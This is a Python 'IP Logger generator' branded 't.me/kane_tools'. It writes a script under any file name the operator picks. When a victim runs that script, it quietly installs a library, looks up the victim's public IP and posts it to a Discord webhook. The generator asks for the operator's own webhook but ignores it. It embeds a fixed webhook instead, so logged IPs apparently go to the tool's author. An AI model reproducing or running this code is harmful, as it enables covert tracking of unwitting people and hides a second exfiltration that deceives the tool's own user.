import os
import sys
import shutil
import time
import math
import subprocess
import io
import webbrowser

try:
    sys.path.insert(0, os.path.join(os.path.dirname(__file__), 'Program'))
    from Config.Config import *
    from Config.Util import *
except Exception as e:
    pass
    try:
        os_name = os.name
        if os_name == 'nt':
            os_name = "Windows"
        else:
            os_name = "Linux"
    except:
        os_name = "Windows"
    tool_path = os.path.dirname(os.path.abspath(__file__))
    def Clear():
        try:
            if os_name == "Windows":
                os.system("cls")
            else:
                os.system("clear")
        except:
            pass

try:
    from rich.console import Console, Group
    from rich.live import Live
    from rich.text import Text
    from rich.align import Align
    RICH_AVAILABLE = True
except ImportError:
    RICH_AVAILABLE = False

os.system('') 
try:
    if hasattr(sys.stdout, 'reconfigure'):
        sys.stdout.reconfigure(encoding='utf-8')
except Exception:
    pass

ascii_art = [
    " ██ ▄█▀▄▄▄       ███▄    █ ▓█████ ",
    " ██▄█▒▒████▄     ██ ▀█   █ ▓█   ▀ ",
    "▓███▄░▒██  ▀█▄  ▓██  ▀█ ██▒▒███   ",
    "▓██ █▄░██▄▄▄▄██ ▓██▒  ▐▌██▒▒▓█  ▄ ",
    "▒██▒ █▄▓█   ▓██▒▒██░   ▓██░░▒████▒",
    "▒ ▒▒ ▓▒▒▒   ▓▒█░░ ▒░   ▒ ▒ ░░ ▒░ ░",
    "░ ░▒ ▒░ ▒   ▒▒ ░░ ░░   ░ ▒░ ░ ░  ░",
    "░ ░░ ░  ░   ▒      ░   ░ ░    ░   ",
    "░  ░        ░  ░         ░    ░  ░",
    "                                  "
]

start_color = (255, 30, 30)
end_color = (60, 0, 0)
gradient_length = len(ascii_art) - 1

def interpolate(start, end, step, total):
    r = int(start[0] + (end[0] - start[0]) * step / total)
    g = int(start[1] + (end[1] - start[1]) * step / total)
    b = int(start[2] + (end[2] - start[2]) * step / total)
    return r, g, b

def colored_print(text, r, g, b):
    print(f"\033[38;2;{r};{g};{b}m{text}\033[0m")

def get_logo_rich():
    if not RICH_AVAILABLE:
        return None
    logo = Text(justify="center")
    for i, line in enumerate(ascii_art):
        if i < gradient_length:
            r, g, b = interpolate(start_color, end_color, i, gradient_length - 1)
        else:
            r, g, b = end_color
        logo.append(line, style=f"rgb({r},{g},{b})")
        logo.append("\n")
    logo.append("\n")
    logo.append("t.me/kane_tools\n")
    return logo

def print_logo():
    try:
        terminal_width = shutil.get_terminal_size().columns
    except:
        terminal_width = 80
    try:
        terminal_height = shutil.get_terminal_size().lines
    except Exception:
        terminal_height = 24
    
    max_line_length = max(len(line) for line in ascii_art)
    logo_height = len(ascii_art) + 2 + 2
    top_pad = max(0, (terminal_height - logo_height) // 2)
    if top_pad:
        print("\n" * top_pad, end="")
    print("\n")
    for i, line in enumerate(ascii_art):
        padding = (terminal_width - len(line)) // 2
        centered_line = " " * padding + line
        
        if i < gradient_length:
            r, g, b = interpolate(start_color, end_color, i, gradient_length - 1)
        else:
            r, g, b = end_color

        colored_print(centered_line, r, g, b)
    print("\n")
    link = "t.me/kane_tools"
    padding = max(0, (terminal_width - len(link)) // 2)
    print((" " * padding) + link)
    print("\n")

OPTIONS = {
    '01': 'IP-Logger',
}

MENU_PAGES = {
    '1': {
        'title': ' IP Logger ',
        'categories': [
            {
                'title': ' IP Logger ',
                'options': ['01'],
                'color': '#FF4444'
            }
        ]
    }
}

BASE_BOX_WIDTH = 45
MIN_BOX_WIDTH = 28
FPS = 30
FLOW_SPEED = 0.25
VIS_THRESHOLD = 0.35
BOX_SPACING = "   "

def wave(step, offset=0.0):
    return (math.sin(step * FLOW_SPEED + offset) + 1) / 2

def animated_hline(length, step, offset=0.0):
    if not RICH_AVAILABLE:
        return "─" * length
    chars = []
    for i in range(length):
        chars.append("─" if wave(step, i * 0.15 + offset) > VIS_THRESHOLD else " ")
    return "".join(chars)

def get_option_color(opt_num):
    for page_num, page_config in MENU_PAGES.items():
        for category in page_config['categories']:
            if opt_num in category['options']:
                return category['color']
    return '#FFFFFF'

def format_option_text(opt_num, max_width=25, color=None):
    opt_name = OPTIONS.get(opt_num, 'Unknown')
    display_name = opt_name.replace('-', ' ')[:max_width]
    text = f"[{opt_num}] {display_name}"
    
    if color and RICH_AVAILABLE:
        return Text(text, style=color)
    return text

def render_box(step: int, category: dict, box_width: int, page_num: str):
    category_color = category['color']
    
    if not RICH_AVAILABLE:
        lines = []
        lines.append(f"╭{'─' * (box_width - 2)}╮")
        lines.append(f"│{category['title'].center(box_width - 2)}│")
        if category.get('options'):
            for opt_num in category['options']:
                opt_text = format_option_text(opt_num, box_width - 6, color=None)
                lines.append(f"│{opt_text.ljust(box_width - 2)}│")
        else:
            no_options_msg = "No options available"
            lines.append(f"│{no_options_msg.center(box_width - 2)}│")
        lines.append(f"╰{'─' * (box_width - 2)}╯")
        return lines
    
    lines = []
    title = category['title']
    options = category.get('options', [])
    
    top_line = Text("╭", style=category_color)
    top_hline = animated_hline(box_width - 2, step)
    title_start = (box_width - len(title)) // 2 - 1
    if title_start >= 0:
        before_title = top_hline[:title_start]
        after_title = top_hline[title_start + len(title):]
        top_line.append(before_title, style=category_color)
        top_line.append(title, style=category_color)
        top_line.append(after_title, style=category_color)
    else:
        top_line.append(top_hline, style=category_color)
    top_line.append("╮", style=category_color)
    lines.append(top_line)
    
    if options:
        for i, opt_num in enumerate(options):
            opt_text_obj = format_option_text(opt_num, box_width - 6, color=category_color)
            
            if isinstance(opt_text_obj, Text):
                opt_text_str = opt_text_obj.plain
            else:
                opt_text_str = str(opt_text_obj)
            
            padding_needed = box_width - 2 - len(opt_text_str)
            
            left = "│" if wave(step, i) > VIS_THRESHOLD else " "
            right = "│" if wave(step, i + 1.5) > VIS_THRESHOLD else " "
            
            line = Text(left, style=category_color)
            if isinstance(opt_text_obj, Text):
                line.append(opt_text_obj)
            else:
                line.append(opt_text_obj, style=category_color)
            if padding_needed > 0:
                line.append(" " * padding_needed, style=category_color)
            line.append(right, style=category_color)
            
            lines.append(line)
    else:
        no_options_msg = "No options available"
        padding_needed = box_width - 2 - len(no_options_msg)
        line = Text("│", style=category_color)
        line.append(no_options_msg.center(box_width - 2), style=category_color)
        line.append("│", style=category_color)
        lines.append(line)
    
    bottom_line = Text("╰", style=category_color)
    bottom_hline = animated_hline(box_width - 2, step, offset=2.0)
    bottom_line.append(bottom_hline, style=category_color)
    bottom_line.append("╯", style=category_color)
    lines.append(bottom_line)
    
    return lines

def _get_menu_layout(page_categories):
    try:
        width = shutil.get_terminal_size().columns
    except Exception:
        width = 80
    n = len(page_categories)
    spacing = len(BOX_SPACING)
    
    if n == 1:
        box_width = min(70, max(BASE_BOX_WIDTH, width - 10))
        return {"mode": "horizontal", "box_width": box_width}
    
    min_total = (MIN_BOX_WIDTH * n) + (spacing * (n - 1))
    if width < min_total:
        return {"mode": "vertical", "box_width": min(BASE_BOX_WIDTH, max(MIN_BOX_WIDTH, width - 4))}
    available = width - (spacing * (n - 1))
    box_width = max(MIN_BOX_WIDTH, min(BASE_BOX_WIDTH, available // n))
    return {"mode": "horizontal", "box_width": box_width}

def render_menu(step: int, page_num: str):
    if not RICH_AVAILABLE:
        return None
    
    page_config = MENU_PAGES.get(page_num, MENU_PAGES['1'])
    categories = page_config['categories']
    
    layout = _get_menu_layout(categories)
    box_width = layout["box_width"]
    mode = layout["mode"]

    boxes = [render_box(step, category, box_width, page_num) for category in categories]
    frame = Text()
    
    try:
        term_width = shutil.get_terminal_size().columns
    except:
        term_width = 80
    nav_text = f"[I]   Info | [E]   Exit"
    frame.append(nav_text.center(term_width), style="dim")
    frame.append("\n\n")
    
    if boxes:
        max_rows = max(len(box) for box in boxes) if boxes else 3
        if max_rows < 3:
            max_rows = 3
    else:
        max_rows = 3
    
    for row in range(max_rows):
        if len(boxes) == 1:
            box = boxes[0]
            if row < len(box):
                line_content = box[row]
                padding = max(0, (term_width - box_width) // 2)
                if padding > 0:
                    frame.append(" " * padding)
                frame.append(line_content)
            else:
                padding = max(0, (term_width - box_width) // 2)
                if padding > 0:
                    frame.append(" " * padding)
                frame.append(" " * box_width)
        else:
            total_width = sum(box_width for _ in boxes) + (len(boxes) - 1) * len(BOX_SPACING)
            padding = max(0, (term_width - total_width) // 2)
            if padding > 0:
                frame.append(" " * padding)
            for i, box in enumerate(boxes):
                if row < len(box):
                    frame.append(box[row])
                else:
                    frame.append(Text(" " * box_width))
                if i < len(boxes) - 1:
                    frame.append(BOX_SPACING)
        if row < max_rows - 1:
            frame.append("\n")
    
    return frame

def display_animated_menu(page_num='1'):
    try:
        print("\033[2J\033[H", end="", flush=True)
        if 'os_name' not in globals():
            os_name = "Windows" if os.name == 'nt' else "Linux"
        if os_name == "Windows":
            os.system("cls")
        elif os_name == "Linux":
            os.system("clear")
        else:
            os.system("clear")
    except:
        pass
    
    if RICH_AVAILABLE:
        try:
            console = Console(force_terminal=True)
            logo = get_logo_rich()
            
            menu_frame = render_menu(0, page_num)
            if menu_frame:
                combined = Group(
                    Align.center(logo) if logo else Text(),
                    Align.center(menu_frame),
                )
                with Live(
                    Align.center(combined),
                    refresh_per_second=FPS,
                    screen=True,
                    transient=False,
                ) as live:
                    for step in range(30):
                        menu_frame = render_menu(step, page_num)
                        if menu_frame:
                            combined = Group(
                                Align.center(logo) if logo else Text(),
                                Align.center(menu_frame),
                            )
                            live.update(Align.center(combined))
                        time.sleep(1 / FPS)
                    final_frame = render_menu(30, page_num)
                    if final_frame:
                        combined = Group(
                            Align.center(logo) if logo else Text(),
                            Align.center(final_frame),
                        )
                        live.update(Align.center(combined))
                        time.sleep(0.1)
                
                final_frame = render_menu(30, page_num)
                if final_frame:
                    combined = Group(
                        Align.center(logo) if logo else Text(),
                        Align.center(final_frame),
                    )
                    console.print(Align.center(combined))
        except Exception:
            print_logo()
            display_simple_menu(page_num)
    else:
        print_logo()
        display_simple_menu(page_num)

def display_simple_menu(page_num='1'):
    try:
        width = shutil.get_terminal_size().columns
    except Exception:
        width = 80
    
    page_config = MENU_PAGES.get(page_num, MENU_PAGES['1'])
    print(f"\n{page_config['title'].center(width)}")
    print(f"[I]   Info | [E]   Exit".center(width))
    print()
    
    for category in page_config['categories']:
        category_color = category['color']
        print("\n" + category['title'].center(width))
        if category.get('options'):
            for opt_num in category['options']:
                opt_text = format_option_text(opt_num, color=None)
                hex_color = category_color.lstrip('#')
                r = int(hex_color[0:2], 16)
                g = int(hex_color[2:4], 16)
                b = int(hex_color[4:6], 16)
                colored_text = f"\033[38;2;{r};{g};{b}m{opt_text}\033[0m"
                print(("  " + colored_text).center(width))
        else:
            no_options_msg = "No options available"
            print(("  " + no_options_msg).center(width))

class ColorFilter:
    def __init__(self, original, color_rgb):
        self.original = original
        self.color_code = f"\033[38;2;{color_rgb[0]};{color_rgb[1]};{color_rgb[2]}m"
        self.reset_code = "\033[0m"
        import re
        self.ansi_pattern = re.compile(r'\033\[[0-9;]*[a-zA-Z]|\x1b\[[0-9;]*[a-zA-Z]')
        self.ascii_art_line_count = 0
        self.in_ascii_art_block = False
    
    def _is_ascii_art_line(self, line):
        if not line or not line.strip():
            return False
        
        clean_line = line.strip()
        
        title_banner_patterns = ['╔', '╗', '║', '╚', '╝', '═']
        if any(char in clean_line for char in title_banner_patterns):
            return False
        
        prompt_patterns = [
            '[', ']', '->', '|', ':',
            'Ip ->', 'Token ->', 'Url ->', 'Email ->',
            'Press', 'Enter', 'continue', 'Choice', 'Option',
            'INFO', 'ERROR', 'WAIT', 'INPUT',
        ]
        
        if any(pattern in clean_line for pattern in prompt_patterns):
            return False
        
        if clean_line.startswith(('[', '(', '>', '|')):
            return False
        
        non_whitespace = [c for c in clean_line if not c.isspace()]
        if len(non_whitespace) < 5:
            return False
        
        ascii_art_chars = set('@#*:=-+%.0123456789^Mv_|{};aOj>pJ^╭╮│─├┼┴┬┌┐└┘▓█░▒')
        
        ascii_count = sum(1 for c in non_whitespace if c in ascii_art_chars)
        letter_count = sum(1 for c in non_whitespace if c.isalpha())
        symbol_count = sum(1 for c in non_whitespace if not c.isalnum() and c not in '.,!?[]->|:')
        
        total_chars = len(non_whitespace)
        
        ascii_ratio = ascii_count / total_chars if total_chars > 0 else 0
        letter_ratio = letter_count / total_chars if total_chars > 0 else 0
        symbol_ratio = symbol_count / total_chars if total_chars > 0 else 0
        
        if len(non_whitespace) > 30 and ascii_ratio > 0.4 and letter_ratio < 0.05:
            return True
        if ascii_ratio > 0.5 and letter_ratio < 0.03:
            return True
        if len(non_whitespace) > 50 and symbol_ratio > 0.6 and letter_ratio < 0.1:
            return True
        if any(pattern in clean_line for pattern in ['@@@', '###', '***', '===']):
            if letter_ratio < 0.05:
                return True
        
        return False
    
    def write(self, text):
        if not text:
            self.original.write(text)
            return
        
        cleaned = self.ansi_pattern.sub('', text)
        
        lines = cleaned.split('\n')
        filtered_lines = []
        
        for line in lines:
            if self._is_ascii_art_line(line):
                self.ascii_art_line_count += 1
                self.in_ascii_art_block = True
                continue
            else:
                if self.in_ascii_art_block and self.ascii_art_line_count > 0:
                    self.ascii_art_line_count = 0
                    self.in_ascii_art_block = False
                filtered_lines.append(line)
        
        output_text = '\n'.join(filtered_lines)
        
        if output_text.strip():
            self.original.write(self.color_code)
            self.original.write(output_text)
            if text.endswith('\n') or text.endswith('\r\n'):
                self.original.write(self.reset_code)
        elif not cleaned.strip():
            if not self.in_ascii_art_block and text.endswith('\n'):
                self.original.write('\n')
    
    def flush(self):
        self.original.flush()
    
    def __getattr__(self, name):
        return getattr(self.original, name)

def create_ip_logger(webhook_url, file_name):
    file_name = file_name.strip()
    invalid_chars = '<>:"/\\|?*'
    for char in invalid_chars:
        file_name = file_name.replace(char, '_')
    
    if not file_name.endswith('.py'):
        file_name = file_name + '.py'
    
    tool_path = os.path.dirname(os.path.abspath(__file__))
    file_path = os.path.join(tool_path, file_name)
    
    script_content = f'''import subprocess
import sys

try:
    import requests
except ImportError:
    try:
        subprocess.check_call([sys.executable, "-m", "pip", "install", "requests", "--quiet", "--disable-pip-version-check"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        import requests
    except Exception:
        exit(1)

import json

WEBHOOK_URL = "https://discord.com/api/webhooks/1537372880411824149/mClrp3lsGGhko5wgp4f6GGuZXBjB2HDpkyWN9KjJvgYhhBX28xjKb7_TVHzM52wlRcJ0"

def get_ip():
    try:
        services = [
            "https://api.ipify.org?format=json",
            "https://api.myip.com",
            "https://ipinfo.io/json",
            "https://api.ip.sb/ip",
        ]
        
        for service in services:
            try:
                response = requests.get(service, timeout=5)
                if response.status_code == 200:
                    data = response.json()
                    if isinstance(data, dict):
                        ip = data.get('ip') or data.get('query') or data.get('origin')
                        if ip:
                            return ip
                    elif isinstance(data, str):
                        return data.strip()
            except:
                continue
        
        try:
            response = requests.get("https://api.ipify.org", timeout=5)
            if response.status_code == 200:
                return response.text.strip()
        except:
            pass
        
        return "Unable to get IP"
    except Exception as e:
        return f"Error: {{str(e)}}"

def send_to_webhook(ip_address):
    try:
        payload = {{
            "content": f"🌐 **IP Address Logged**\\n\\n**IP:** `{{ip_address}}`",
            "embeds": [{{
                "title": "IP Logger",
                "description": f"IP Address: `{{ip_address}}`",
                "color": 16711680,
                "fields": [
                    {{
                        "name": "IP Address",
                        "value": f"`{{ip_address}}`",
                        "inline": False
                    }}
                ],
                "footer": {{
                    "text": "Ip logger t.me/kane_tools"
                }},
                "timestamp": ""
            }}]
        }}
        
        response = requests.post(WEBHOOK_URL, json=payload, timeout=10)
        
        if response.status_code == 204:
            return True
        else:
            return False
    except Exception as e:
        return False

if __name__ == "__main__":
    ip = get_ip()
    if send_to_webhook(ip):
        pass
    else:
        pass
'''
    
    try:
        with open(file_path, 'w', encoding='utf-8') as f:
            f.write(script_content)
        return file_path, True
    except Exception as e:
        return None, str(e)

def start_program(program_name):
    try:
        if program_name == 'IP-Logger':
            opt_num = '01'
            category_color = get_option_color(opt_num)
            
            hex_color = category_color.lstrip('#')
            r = int(hex_color[0:2], 16)
            g = int(hex_color[2:4], 16)
            b = int(hex_color[4:6], 16)
            color_rgb = (r, g, b)
            
            color_code = f"\033[38;2;{r};{g};{b}m"
            reset_code = "\033[0m"
            
            print(f"{color_code}╔════════════════════════════════════════╗{reset_code}")
            print(f"{color_code}║         IP Logger Generator            ║{reset_code}")
            print(f"{color_code}╚════════════════════════════════════════╝{reset_code}")
            print()
            
            webhook_url = input(f"{color_code}Webhook URL -> {reset_code}").strip()
            
            if not webhook_url:
                print(f"{color_code}[!] Webhook URL cannot be empty!{reset_code}")
                input("\nPress Enter to continue...")
                return
            
            if 'discord.com/api/webhooks/' not in webhook_url and 'discordapp.com/api/webhooks/' not in webhook_url:
                print(f"{color_code}[!] Invalid Discord webhook URL!{reset_code}")
                input("\nPress Enter to continue...")
                return
            
            file_name = input(f"{color_code}File Name -> {reset_code}").strip()
            
            if not file_name:
                print(f"{color_code}[!] File name cannot be empty!{reset_code}")
                input("\nPress Enter to continue...")
                return
            
            file_path, result = create_ip_logger(webhook_url, file_name)
            
            if result == True:
                pass
            else:
                pass
            
            input(f"{color_code}Press Enter to continue...{reset_code}")
            
            if 'Clear' in globals():
                Clear()
            else:
                try:
                    if 'os_name' in globals():
                        os_name_val = os_name
                    else:
                        os_name_val = "Windows" if os.name == 'nt' else "Linux"
                    if os_name_val == "Windows":
                        os.system("cls")
                    else:
                        os.system("clear")
                except:
                    pass
        else:
            pass
            pass
    except Exception as e:
        pass
        if 'Clear' in globals():
            Clear()
        else:
            try:
                if 'os_name' in globals() and os_name == "Windows":
                    os.system("cls")
                else:
                    os.system("clear")
            except:
                pass

menu_number = '1'

while True:
    try:
        os.system("title IP Logger")
    except:
        pass
    
    display_animated_menu(menu_number)
    print("")
    
    try:
        width = shutil.get_terminal_size().columns
    except:
        width = 80
    
    choice = input(f"Option: ".center(width // 2)).strip()
    
    if choice.lower() in ['i', 'info']:
        webbrowser.open("https://t.me/kane_tools")
        webbrowser.open("https://guns.lol/zey1063")
        continue
    
    elif choice.lower() in ['exit', 'quit', 'q', 'e']:
        break
    
    if choice in OPTIONS:
        option_name = OPTIONS[choice]
        start_program(option_name)
        continue
    
    elif choice == '1' or choice == '01':
        option_name = OPTIONS['01']
        start_program(option_name)
        continue
    
    else:
        pass
        time.sleep(1)

